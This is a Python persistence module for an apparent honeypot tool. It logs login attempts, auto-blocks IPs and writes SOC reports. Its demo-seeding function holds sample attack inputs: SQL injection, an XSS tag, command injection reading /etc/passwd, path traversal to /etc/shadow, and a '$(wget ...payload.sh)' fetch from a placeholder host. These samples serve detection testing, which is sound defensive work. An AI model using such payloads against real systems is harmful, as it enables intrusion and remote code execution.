"""Persistence layer for honeypot telemetry, IP blocklist, demo seeding, and reports."""

from datetime import datetime, timedelta, timezone
import hashlib
import json
import os
import random
from typing import Dict, List

import pandas as pd

from src.config import AUTO_BLOCK_THRESHOLD, BLOCKLIST_FILE, LOG_FILE
from src.detector import analyze_heuristics


def _ensure_parent(filepath: str) -> None:
    parent = os.path.dirname(filepath)
    if parent:
        os.makedirs(parent, exist_ok=True)


def write_event(event: dict, log_path: str = LOG_FILE) -> dict:
    """Append a timestamped event dictionary to the JSONL log file."""
    _ensure_parent(log_path)
    record = dict(event)
    record.setdefault("timestamp", datetime.now(timezone.utc).isoformat())
    with open(log_path, "a", encoding="utf-8") as handle:
        handle.write(json.dumps(record) + "\n")
    return record


def load_attempts(log_path: str = LOG_FILE) -> pd.DataFrame:
    """Load captured honeypot interaction events as a normalized DataFrame."""
    if not os.path.exists(log_path):
        return pd.DataFrame()
    rows: List[dict] = []
    with open(log_path, encoding="utf-8") as handle:
        for line in handle:
            line = line.strip()
            if not line:
                continue
            try:
                obj = json.loads(line)
                if obj.get("type") == "login_attempt":
                    rows.append(obj)
            except json.JSONDecodeError:
                continue

    if not rows:
        return pd.DataFrame()

    df = pd.DataFrame(rows)
    df["timestamp"] = pd.to_datetime(df["timestamp"], utc=True, errors="coerce")
    df = df.dropna(subset=["timestamp"])

    defaults = {
        "threat": "Unknown",
        "risk_score": 0,
        "attack_type": "Unknown",
        "endpoint": "user_sso",
        "ip": "unknown",
        "username": "",
        "user_agent": "unknown",
        "engine": "Unknown",
        "analysis": "",
    }
    for col, default_val in defaults.items():
        if col not in df.columns:
            df[col] = default_val
    if "mitre_ids" not in df.columns:
        df["mitre_ids"] = [[] for _ in range(len(df))]
    if "matched_rules" not in df.columns:
        df["matched_rules"] = [[] for _ in range(len(df))]

    return df


def count_ip_attempts(ip: str, log_path: str = LOG_FILE) -> int:
    df = load_attempts(log_path)
    if df.empty:
        return 0
    return int((df["ip"] == ip).sum())


def load_blocklist(blocklist_path: str = BLOCKLIST_FILE) -> Dict[str, dict]:
    if not os.path.exists(blocklist_path):
        return {}
    try:
        with open(blocklist_path, encoding="utf-8") as handle:
            data = json.load(handle)
            return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def save_blocklist(blocklist: Dict[str, dict], blocklist_path: str = BLOCKLIST_FILE) -> None:
    _ensure_parent(blocklist_path)
    with open(blocklist_path, "w", encoding="utf-8") as handle:
        json.dump(blocklist, handle, indent=2)


def is_ip_blocked(ip: str, blocklist_path: str = BLOCKLIST_FILE) -> bool:
    return ip in load_blocklist(blocklist_path)


def block_ip(ip: str, reason: str, blocklist_path: str = BLOCKLIST_FILE) -> None:
    blocklist = load_blocklist(blocklist_path)
    blocklist[ip] = {
        "reason": reason,
        "blocked_at": datetime.now(timezone.utc).isoformat(),
    }
    save_blocklist(blocklist, blocklist_path)


def unblock_ip(ip: str, blocklist_path: str = BLOCKLIST_FILE) -> None:
    blocklist = load_blocklist(blocklist_path)
    if ip in blocklist:
        del blocklist[ip]
        save_blocklist(blocklist, blocklist_path)


def evaluate_auto_block(
    ip: str,
    threat: str,
    log_path: str = LOG_FILE,
    blocklist_path: str = BLOCKLIST_FILE,
    threshold: int = AUTO_BLOCK_THRESHOLD,
) -> bool:
    """Automatically quarantine an IP if Critical or repeated High threats exceed threshold."""
    if ip in ("unknown", ""):
        return False
    if threat == "Critical":
        block_ip(ip, "Immediate quarantine: Critical threat payload detected.", blocklist_path)
        return True
    df = load_attempts(log_path)
    if df.empty:
        return False
    high_or_crit = df[(df["ip"] == ip) & (df["threat"].isin(["High", "Critical"]))]
    if len(high_or_crit) >= threshold:
        block_ip(
            ip,
            f"Auto-quarantined after {len(high_or_crit)} High/Critical events.",
            blocklist_path,
        )
        return True
    return False


def clear_all_data(log_path: str = LOG_FILE, blocklist_path: str = BLOCKLIST_FILE) -> None:
    for path in (log_path, blocklist_path):
        if os.path.exists(path):
            os.remove(path)


def generate_demo_events(count: int = 12, log_path: str = LOG_FILE, blocklist_path: str = BLOCKLIST_FILE) -> int:
    """Populate realistic simulated attack telemetry for testing and demonstrations."""
    samples = [
        ("185.220.101.42", "admin_console", "admin' OR 1=1 --", "pass123", "sqlmap/1.8.4#stable"),
        ("45.155.205.91", "ssh_terminal", "root", "; cat /etc/passwd && whoami", "curl/8.7.1"),
        ("198.51.100.77", "api_gateway", "svc_deploy", "sk-prod-9981234567890abcdef", "python-requests/2.32.3"),
        ("91.240.118.14", "user_sso", "<script>document.cookie</script>", "test1234", "Mozilla/5.0 Chrome/125.0"),
        ("103.214.112.5", "admin_console", "administrator", "admin123", "Mozilla/5.0 Hydra/9.5"),
        ("203.0.113.19", "user_sso", "j.miller@corp.local", "Summer2026!", "Mozilla/5.0 Chrome/125.0"),
        ("185.220.101.42", "admin_console", "root", "UNION SELECT username, password FROM users--", "sqlmap/1.8.4#stable"),
        ("77.91.124.88", "ssh_terminal", "ubuntu", "../../etc/shadow", "curl/8.7.1"),
        ("172.16.0.44", "api_gateway", "internal_ci", "Bearer AKIAIOSFODNN7EXAMPLE", "python-requests/2.32.3"),
        ("45.155.205.91", "admin_console", "sysadmin", "toor", "Mozilla/5.0 Hydra/9.5"),
        ("192.0.2.55", "user_sso", "alice.chen", "wrongpass99", "Mozilla/5.0 Chrome/125.0"),
        ("185.220.101.42", "ssh_terminal", "postgres", "$(wget http://malicious.example/payload.sh)", "sqlmap/1.8.4#stable"),
    ]
    now = datetime.now(timezone.utc)
    written = 0
    for idx in range(count):
        ip, endpoint, username, pwd, ua = samples[idx % len(samples)]
        prior = count_ip_attempts(ip, log_path)
        heuristics = analyze_heuristics(username, pwd, ua, endpoint, prior)
        ts = (now - timedelta(minutes=random.randint(2, 360))).isoformat()
        event = {
            "type": "login_attempt",
            "timestamp": ts,
            "endpoint": endpoint,
            "ip": ip,
            "username": username,
            "user_agent": ua,
            "password_sha256": hashlib.sha256(pwd.encode()).hexdigest(),
            "password_length": len(pwd),
            "threat": heuristics["threat"],
            "risk_score": heuristics["risk_score"],
            "attack_type": heuristics["attack_type"],
            "matched_rules": heuristics["matched_rules"],
            "mitre_ids": heuristics["mitre_ids"],
            "engine": "Simulated Telemetry (Heuristic Engine)",
            "analysis": (
                f"Threat level: {heuristics['threat']}\n"
                f"Attack type: {heuristics['attack_type']}\n"
                f"Explanation: Simulated attack event matching {', '.join(heuristics['matched_rules']) or 'baseline probe'}.\n"
                f"Recommended action: Review IP {ip} activity and enforce WAF/firewall rules."
            ),
        }
        write_event(event, log_path)
        evaluate_auto_block(ip, heuristics["threat"], log_path, blocklist_path)
        written += 1
    return written


def build_markdown_report(df: pd.DataFrame, blocklist: Dict[str, dict]) -> str:
    """Generate a structured Markdown SOC incident summary report."""
    now_str = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    if df.empty:
        return f"# SentinelTrap AI Incident Report\n\nGenerated: {now_str}\n\nNo events recorded.\n"

    total = len(df)
    crit_count = int((df["threat"] == "Critical").sum())
    high_count = int((df["threat"] == "High").sum())
    avg_risk = round(float(df["risk_score"].mean()), 1)
    unique_ips = int(df["ip"].nunique())

    top_vectors = df["attack_type"].value_counts().head(5)
    top_ips = df["ip"].value_counts().head(5)

    lines = [
        "# 🛡️ SentinelTrap AI — SOC Incident Report",
        f"**Generated:** {now_str}",
        "",
        "## Executive Summary",
        f"- **Total Captured Interactions:** {total}",
        f"- **Critical / High Threats:** {crit_count} Critical, {high_count} High",
        f"- **Average Risk Score:** {avg_risk} / 100",
        f"- **Unique Source IPs:** {unique_ips}",
        f"- **Quarantined (Blocked) IPs:** {len(blocklist)}",
        "",
        "## Top Attack Vectors",
    ]
    for vec, cnt in top_vectors.items():
        lines.append(f"- **{vec}:** {cnt} events")

    lines.extend(["", "## Top Source IPs"])
    for ip, cnt in top_ips.items():
        status = "QUARANTINED" if ip in blocklist else "Active"
        lines.append(f"- `{ip}` — {cnt} events ({status})")

    lines.extend(["", "## Recent High/Critical Incidents"])
    severe = df[df["threat"].isin(["Critical", "High"])].sort_values("timestamp", ascending=False).head(10)
    if severe.empty:
        lines.append("- None recorded.")
    else:
        for _, row in severe.iterrows():
            ts = row["timestamp"].strftime("%Y-%m-%d %H:%M:%S UTC")
            lines.append(
                f"- **[{row['threat']}]** `{ts}` | IP `{row['ip']}` | Endpoint `{row['endpoint']}` | "
                f"Vector: {row['attack_type']} (Risk {row['risk_score']}/100)"
            )

    return "\n".join(lines) + "\n"
